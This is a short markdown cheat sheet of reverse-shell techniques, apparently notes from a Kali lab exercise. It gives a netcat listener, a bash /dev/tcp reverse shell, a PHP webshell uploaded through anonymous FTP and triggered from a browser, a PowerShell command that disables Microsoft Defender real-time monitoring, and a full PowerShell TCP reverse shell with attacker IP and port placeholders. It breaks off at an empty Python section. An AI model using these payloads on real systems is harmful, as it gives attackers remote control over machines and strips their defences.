### Connect to Target using Bash Shell and Netcat
* Setup a netcat listener on host device: `nc -nlvp 4449`
* Connect to the target server via SSH
* Create a shell to connect with the nc listener: `/bin/bash -i >& /dev/tcp/10.0.99.162/4449 0>&1` (the IP is the DHCP IP from the host kali machine)

### Upload New Reverse Shell PHP Script
* PHP Script: `<?php $shell = exec("/bin/bash -i >& /dev/tcp/10.0.99.107/4449 0>&1"); ?>`
* Upload the PHP script: `ftp-upload -h 10.0.5.25 -u anonymous --password 123 -d /upload/ zdfgh.php`
* Navigate to the script via web browser: `http://10.0.5.25/upload/zdfgh.php`
* Look at the nc listener on the host kali machine and a reverse bash shell should be connected with the target

### Windows Reverse Shell
* Setup netcat listener on Kali: `nc -nlvp 4449`
* Turn off Microsoft Defender using admin PowerShell: `Set-MpPreference -DisableRealTimeMonitoring $true`

* Below is a reverse shell command used in cmd (Make sure to change `ATTACKERIP` and `ATTACKERPORT`):

`powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`

* If the ATTACKERIP and ATTACKERPORT are both correct, go back to Kali netcat listener and there should be a new shell connection

### Python Reverse Shell
* One liner: 
